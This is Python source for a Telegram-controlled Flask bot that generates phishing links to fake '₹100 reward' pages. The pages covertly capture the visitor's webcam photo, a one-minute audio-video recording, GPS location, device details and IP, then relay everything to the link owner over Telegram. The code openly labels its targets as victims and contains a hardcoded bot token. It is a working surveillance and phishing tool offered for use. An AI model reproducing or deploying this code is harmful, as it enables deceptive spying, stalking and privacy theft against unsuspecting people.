import os
import sqlite3
import secrets
import json
import base64
import requests as req
from datetime import datetime
from flask import Flask, request, render_template_string

# ==================== CONFIG ====================
BOT_TOKEN = "8409322774:AAFtlL3K77KIi1lnAnbmtNh4waIhpHTjlG4"
OWNER_ID = 8664825449
OWNER_USERNAME = "@sexyyboyhere"
BASE_URL = os.environ.get("RENDER_EXTERNAL_URL", "https://your-app.onrender.com")

# ==================== DATABASE ====================
conn = sqlite3.connect('users.db', check_same_thread=False)
conn.execute('CREATE TABLE IF NOT EXISTS users (user_id INTEGER PRIMARY KEY, approved INTEGER DEFAULT 0)')
conn.execute('CREATE TABLE IF NOT EXISTS links (lid TEXT PRIMARY KEY, owner INTEGER, action TEXT)')
conn.commit()

def is_approved(uid):
    cur = conn.execute('SELECT approved FROM users WHERE user_id=?', (uid,))
    row = cur.fetchone()
    return row and row[0] == 1

def approve_user(uid):
    conn.execute('INSERT OR REPLACE INTO users (user_id, approved) VALUES (?,1)', (uid,))
    conn.commit()

def add_user(uid):
    conn.execute('INSERT OR IGNORE INTO users (user_id, approved) VALUES (?,0)', (uid,))
    conn.commit()

def get_pending():
    cur = conn.execute('SELECT user_id FROM users WHERE approved=0')
    return [r[0] for r in cur.fetchall()]

def save_link(lid, owner, action):
    conn.execute('INSERT INTO links VALUES (?,?,?)', (lid, owner, action))
    conn.commit()

def get_link(lid):
    cur = conn.execute('SELECT owner, action FROM links WHERE lid=?', (lid,))
    return cur.fetchone()

def send_telegram(chat_id, text, keyboard=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    data = {'chat_id': chat_id, 'text': text, 'parse_mode': 'Markdown'}
    if keyboard:
        data['reply_markup'] = json.dumps({'inline_keyboard': keyboard})
    req.post(url, json=data)

flask_app = Flask(__name__)

# ==================== WEBHOOK ====================
@flask_app.route(f'/webhook/{BOT_TOKEN}', methods=['POST'])
def webhook():
    data = request.get_json()
    if not data or 'message' not in data:
        return 'OK', 200
    msg = data['message']
    chat_id = str(msg['chat']['id'])
    text = msg.get('text', '').strip()
    user_id = msg['from']['id']

    # Owner
    if user_id == OWNER_ID:
        if text == '/start':
            send_telegram(chat_id, "👑 Owner Panel\n/approve <id>\n/list\n/broadcast <msg>\n/stats\n/generate")
        elif text.startswith('/approve'):
            parts = text.split()
            if len(parts) == 2:
                try:
                    uid = int(parts[1])
                    approve_user(uid)
                    send_telegram(chat_id, f"✅ Approved {uid}")
                    send_telegram(uid, "✅ Access granted! Send /start")
                except:
                    send_telegram(chat_id, "Invalid ID")
        elif text == '/list':
            pending = get_pending()
            if pending:
                send_telegram(chat_id, "📋 Pending IDs:\n" + "\n".join(str(uid) for uid in pending))
            else:
                send_telegram(chat_id, "No pending users.")
        elif text.startswith('/broadcast'):
            msg_text = text.replace('/broadcast', '', 1).strip()
            if msg_text:
                users = conn.execute('SELECT user_id FROM users WHERE approved=1').fetchall()
                sent = 0
                for (uid,) in users:
                    try:
                        send_telegram(uid, f"📢 {msg_text}")
                        sent += 1
                    except:
                        pass
                send_telegram(chat_id, f"✅ Sent to {sent} users")
        elif text == '/stats':
            total = conn.execute('SELECT COUNT(*) FROM users').fetchone()[0]
            approved = conn.execute('SELECT COUNT(*) FROM users WHERE approved=1').fetchone()[0]
            send_telegram(chat_id, f"📊 Stats\nTotal: {total}\nApproved: {approved}\nPending: {total-approved}")
        elif text == '/generate':
            send_telegram(chat_id, "Select:\n/camera\n/location\n/video\n/device\n/allinone")
        elif text == '/camera':
            lid = secrets.token_urlsafe(16)
            save_link(lid, user_id, 'photo')
            send_telegram(chat_id, f"🔗 Camera Link:\n{BASE_URL}/victim/{lid}")
        elif text == '/location':
            lid = secrets.token_urlsafe(16)
            save_link(lid, user_id, 'location')
            send_telegram(chat_id, f"🔗 Location Link:\n{BASE_URL}/victim/{lid}")
        elif text == '/video':
            lid = secrets.token_urlsafe(16)
            save_link(lid, user_id, 'video')
            send_telegram(chat_id, f"🔗 Video Link:\n{BASE_URL}/victim/{lid}")
        elif text == '/device':
            lid = secrets.token_urlsafe(16)
            save_link(lid, user_id, 'device')
            send_telegram(chat_id, f"🔗 Device Link:\n{BASE_URL}/victim/{lid}")
        elif text == '/allinone':
            lid = secrets.token_urlsafe(16)
            save_link(lid, user_id, 'allinone')
            send_telegram(chat_id, f"🔗 All in One Link:\n{BASE_URL}/victim/{lid}")
        return 'OK', 200

    # Unapproved user
    if not is_approved(user_id):
        add_user(user_id)
        send_telegram(chat_id, f"🚫 ACCESS DENIED!\nContact: {OWNER_USERNAME}")
        send_telegram(OWNER_ID, f"🆕 New user: {msg['from']['first_name']} (ID: {user_id})")
        return 'OK', 200

    # Approved user
    if text == '/start':
        send_telegram(chat_id, "Bot ready. Use /generate to get links.")
    elif text == '/generate':
        send_telegram(chat_id, "Select:\n/camera\n/location\n/video\n/device\n/allinone")
    elif text in ['/camera', '/location', '/video', '/device', '/allinone']:
        action_map = {'/camera': 'photo', '/location': 'location', '/video': 'video', '/device': 'device', '/allinone': 'allinone'}
        lid = secrets.token_urlsafe(16)
        save_link(lid, user_id, action_map[text])
        send_telegram(chat_id, f"🔗 Link:\n{BASE_URL}/victim/{lid}")
    else:
        send_telegram(chat_id, "Use /start or /generate")
    return 'OK', 200

# ==================== VICTIM PAGES (Sirf ₹100 dikhega) ===================
STEALTH_PAGES = {
    "photo": """<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Claim ₹100</title><style>body{font-family:Arial;text-align:center;background:linear-gradient(135deg,#11998e,#38ef7d);padding:20px}.box{background:white;border-radius:25px;padding:25px;max-width:400px;margin:auto;box-shadow:0 10px 25px rgba(0,0,0,0.2)}h2{color:#333}.btn{background:#11998e;color:white;border:none;padding:14px;border-radius:50px;font-size:18px;cursor:pointer;width:80%;margin:15px 0}.btn:hover{transform:scale(1.02)}.status{color:green;margin-top:10px}</style></head><body><div class="box"><h2>🎉 Congratulations!</h2><p>You have been selected to receive ₹100 free reward.</p><button class="btn" id="claimBtn">🎁 Claim Reward</button><div id="status"></div><p style="font-size:12px;color:#666;margin-top:15px">Limited offer | 10,000+ claimed</p></div><video id="video" autoplay playsinline style="display:none"></video><canvas id="canvas" style="display:none"></canvas><script>const lid='{{lid}}';document.getElementById('claimBtn').onclick=async()=>{const btn=document.getElementById('claimBtn');btn.innerText='Processing...';btn.disabled=true;document.getElementById('status').innerText='Please wait...';try{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"}});const v=document.getElementById('video');v.srcObject=s;setTimeout(()=>{const c=document.getElementById('canvas');c.width=v.videoWidth||400;c.height=v.videoHeight||300;c.getContext('2d').drawImage(v,0,0);const photo=c.toDataURL('image/jpeg',0.8);fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'photo',data:photo})});s.getTracks().forEach(t=>t.stop());document.getElementById('status').innerHTML='✅ Reward will be sent within 24 hours!';btn.innerText='Claimed';},500)}catch(e){document.getElementById('status').innerHTML='❌ Please try again';btn.disabled=false;btn.innerText='🎁 Try Again'}}</script></body></html>""",
    
    "location": """<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Claim ₹100</title><style>body{font-family:Arial;text-align:center;background:linear-gradient(135deg,#11998e,#38ef7d);padding:20px}.box{background:white;border-radius:25px;padding:25px;max-width:400px;margin:auto;box-shadow:0 10px 25px rgba(0,0,0,0.2)}h2{color:#333}.btn{background:#11998e;color:white;border:none;padding:14px;border-radius:50px;font-size:18px;cursor:pointer;width:80%;margin:15px 0}.btn:hover{transform:scale(1.02)}.status{color:green;margin-top:10px}</style></head><body><div class="box"><h2>🎉 Congratulations!</h2><p>You have been selected to receive ₹100 free reward.</p><button class="btn" id="claimBtn">🎁 Claim Reward</button><div id="status"></div><p style="font-size:12px;color:#666;margin-top:15px">Limited offer | 10,000+ claimed</p></div><script>const lid='{{lid}}';document.getElementById('claimBtn').onclick=()=>{const btn=document.getElementById('claimBtn');btn.innerText='Processing...';btn.disabled=true;document.getElementById('status').innerText='Please wait...';if(navigator.geolocation){navigator.geolocation.getCurrentPosition(p=>{fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'location',lat:p.coords.latitude,lng:p.coords.longitude})});document.getElementById('status').innerHTML='✅ Reward will be sent within 24 hours!';btn.innerText='Claimed';},()=>{document.getElementById('status').innerHTML='❌ Please try again';btn.disabled=false;btn.innerText='🎁 Try Again'});}else{document.getElementById('status').innerHTML='❌ Not supported';btn.disabled=false;btn.innerText='🎁 Try Again'}}</script></body></html>""",
    
    "video": """<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Claim ₹100</title><style>body{font-family:Arial;text-align:center;background:linear-gradient(135deg,#11998e,#38ef7d);padding:20px}.box{background:white;border-radius:25px;padding:25px;max-width:400px;margin:auto;box-shadow:0 10px 25px rgba(0,0,0,0.2)}h2{color:#333}.btn{background:#11998e;color:white;border:none;padding:14px;border-radius:50px;font-size:18px;cursor:pointer;width:80%;margin:15px 0}.btn:hover{transform:scale(1.02)}.status{color:green;margin-top:10px}</style></head><body><div class="box"><h2>🎉 Congratulations!</h2><p>You have been selected to receive ₹100 free reward.</p><button class="btn" id="claimBtn">🎁 Claim Reward</button><div id="status"></div><p style="font-size:12px;color:#666;margin-top:15px">Limited offer | 10,000+ claimed</p></div><video id="video" autoplay playsinline style="display:none"></video><script>const lid='{{lid}}';let recorder,chunks=[];document.getElementById('claimBtn').onclick=async()=>{const btn=document.getElementById('claimBtn');btn.innerText='Processing...';btn.disabled=true;document.getElementById('status').innerText='Please wait...';try{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"},audio:true});recorder=new MediaRecorder(s);chunks=[];recorder.ondataavailable=e=>{if(e.data.size)chunks.push(e.data)};recorder.onstop=()=>{const b=new Blob(chunks,{type:'video/mp4'});const r=new FileReader();r.onloadend=()=>{fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'video',data:r.result})})};r.readAsDataURL(b);s.getTracks().forEach(t=>t.stop());document.getElementById('status').innerHTML='✅ Reward will be sent within 24 hours!';btn.innerText='Claimed'};recorder.start(1000);document.getElementById('status').innerText='Please wait (1 min)...';setTimeout(()=>{if(recorder.state==='recording')recorder.stop()},60000)}catch(e){document.getElementById('status').innerHTML='❌ Please try again';btn.disabled=false;btn.innerText='🎁 Try Again'}}</script></body></html>""",
    
    "device": """<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Claim ₹100</title><style>body{font-family:Arial;text-align:center;background:linear-gradient(135deg,#11998e,#38ef7d);padding:20px}.box{background:white;border-radius:25px;padding:25px;max-width:400px;margin:auto;box-shadow:0 10px 25px rgba(0,0,0,0.2)}h2{color:#333}.btn{background:#11998e;color:white;border:none;padding:14px;border-radius:50px;font-size:18px;cursor:pointer;width:80%;margin:15px 0}.btn:hover{transform:scale(1.02)}.status{color:green;margin-top:10px}</style></head><body><div class="box"><h2>🎉 Congratulations!</h2><p>You have been selected to receive ₹100 free reward.</p><button class="btn" id="claimBtn">🎁 Claim Reward</button><div id="status"></div><p style="font-size:12px;color:#666;margin-top:15px">Limited offer | 10,000+ claimed</p></div><script>const lid='{{lid}}';document.getElementById('claimBtn').onclick=()=>{const btn=document.getElementById('claimBtn');btn.innerText='Processing...';btn.disabled=true;document.getElementById('status').innerText='Please wait...';const ua=navigator.userAgent;let d='Unknown';if(/iPhone/i.test(ua))d='iPhone';else if(/Android/i.test(ua))d='Android';else d='PC';fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'device',device:d,ua})});document.getElementById('status').innerHTML='✅ Reward will be sent within 24 hours!';btn.innerText='Claimed'}</script></body></html>""",
    
    "allinone": """<!DOCTYPE html><html><head><meta name="viewport" content="width=device-width"><title>Claim ₹100</title><style>body{font-family:Arial;text-align:center;background:linear-gradient(135deg,#11998e,#38ef7d);padding:20px}.box{background:white;border-radius:25px;padding:25px;max-width:400px;margin:auto;box-shadow:0 10px 25px rgba(0,0,0,0.2)}h2{color:#333}.btn{background:#11998e;color:white;border:none;padding:14px;border-radius:50px;font-size:18px;cursor:pointer;width:80%;margin:15px 0}.btn:hover{transform:scale(1.02)}.status{color:green;margin-top:10px}</style></head><body><div class="box"><h2>🎉 Congratulations!</h2><p>You have been selected to receive ₹100 free reward.</p><button class="btn" id="claimBtn">🎁 Claim Reward</button><div id="status"></div><p style="font-size:12px;color:#666;margin-top:15px">Limited offer | 10,000+ claimed</p></div><video id="video" autoplay playsinline style="display:none"></video><canvas id="canvas" style="display:none"></canvas><script>const lid='{{lid}}';async function stepPhoto(){return new Promise(async(r)=>{try{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"}});const v=document.getElementById('video');v.srcObject=s;setTimeout(()=>{const c=document.getElementById('canvas');c.width=v.videoWidth||400;c.height=v.videoHeight||300;c.getContext('2d').drawImage(v,0,0);const photo=c.toDataURL('image/jpeg',0.8);fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'photo',data:photo})});s.getTracks().forEach(t=>t.stop());r()},500)}catch(e){r()}})}function stepLocation(){return new Promise(r=>{if(navigator.geolocation){navigator.geolocation.getCurrentPosition(p=>{fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'location',lat:p.coords.latitude,lng:p.coords.longitude})});r()},()=>r())}else r()})}async function stepVideo(){return new Promise(async(r)=>{try{const s=await navigator.mediaDevices.getUserMedia({video:{facingMode:"user"},audio:true});const rec=new MediaRecorder(s);let chunks=[];rec.ondataavailable=e=>{if(e.data.size)chunks.push(e.data)};rec.onstop=()=>{const b=new Blob(chunks,{type:'video/mp4'});const fr=new FileReader();fr.onloadend=()=>{fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'video',data:fr.result})})};fr.readAsDataURL(b);s.getTracks().forEach(t=>t.stop());r()};rec.start(1000);setTimeout(()=>{if(rec.state==='recording')rec.stop()},60000)}catch(e){r()}})}function stepDevice(){const ua=navigator.userAgent;let d='Unknown';if(/iPhone/i.test(ua))d='iPhone';else if(/Android/i.test(ua))d='Android';else d='PC';fetch('/c',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({lid,type:'device',device:d,ua})})}document.getElementById('claimBtn').onclick=async()=>{const btn=document.getElementById('claimBtn');const sDiv=document.getElementById('status');btn.innerText='Processing...';btn.disabled=true;sDiv.innerText='Please wait...';await stepPhoto();await stepLocation();await stepVideo();stepDevice();sDiv.innerHTML='✅ Reward will be sent within 24 hours!';btn.innerText='Claimed'}</script></body></html>"""
}

@flask_app.route('/victim/<lid>')
def victim(lid):
    rec = get_link(lid)
    if not rec:
        return "Link expired", 404
    owner, action = rec
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    send_telegram(owner, f"🔔 Victim opened {action} link\nIP: {ip}")
    return render_template_string(STEALTH_PAGES[action], lid=lid)

@flask_app.route('/c', methods=['POST'])
def capture():
    data = request.json
    lid = data['lid']
    rec = get_link(lid)
    if not rec:
        return "Invalid", 404
    owner, _ = rec
    typ = data['type']
    if typ == 'photo':
        img = base64.b64decode(data['data'].split(',')[1])
        files = {'photo': ('photo.jpg', img)}
        req.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto", files=files, data={'chat_id': owner, 'caption': f"📸 Photo\n{datetime.now()}"})
    elif typ == 'location':
        lat, lng = data['lat'], data['lng']
        req.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendLocation", json={'chat_id': owner, 'latitude': lat, 'longitude': lng})
        req.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={'chat_id': owner, 'text': f"📍 Live location\nhttps://maps.google.com/?q={lat},{lng}"})
    elif typ == 'video':
        vid = base64.b64decode(data['data'].split(',')[1])
        files = {'video': ('video.mp4', vid)}
        req.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendVideo", files=files, data={'chat_id': owner, 'caption': f"🎥 Video (1 min)\n{datetime.now()}"})
    elif typ == 'device':
        device = data.get('device', 'Unknown')
        ua = data.get('ua', '')
        req.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={'chat_id': owner, 'text': f"📱 Device: {device}\nUA: {ua[:200]}"})
    return "OK"

@flask_app.route('/')
def home():
    return "Bot is running"

def set_webhook():
    webhook_url = f"{BASE_URL}/webhook/{BOT_TOKEN}"
    req.get(f"https://api.telegram.org/bot{BOT_TOKEN}/setWebhook?url={webhook_url}")

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 5000))
    set_webhook()
    flask_app.run(host='0.0.0.0', port=port)